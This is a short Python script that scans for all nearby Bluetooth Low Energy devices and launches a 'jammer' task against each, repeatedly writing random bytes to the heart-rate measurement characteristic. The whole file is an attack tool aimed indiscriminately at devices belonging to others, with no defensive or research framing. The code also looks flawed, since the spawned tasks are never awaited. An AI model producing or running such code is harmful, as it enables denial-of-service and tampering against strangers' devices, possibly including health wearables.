import asyncio
from bleak import BleakScanner, BleakClient
import random

async def jam_device(address):
    async with BleakClient(address) as client:
        while True:
            # Send random data to the device
            random_data = bytes(random.getrandbits(8) for _ in range(20))
            try:
                await client.write_gatt_char('00002a37-0000-1000-8000-00805f9b34fb', random_data, response=True)
            except Exception as e:
                print(f"Error writing to device {address}: {e}")
            await asyncio.sleep(0.1)

async def scan_and_jam():
    devices = await BleakScanner.discover(10)
    for device in devices:
        print(f"Found device: {device.name} with address: {device.address}")
        asyncio.create_task(jam_device(device.address))

# Run the scanner and jammer
asyncio.run(scan_and_jam())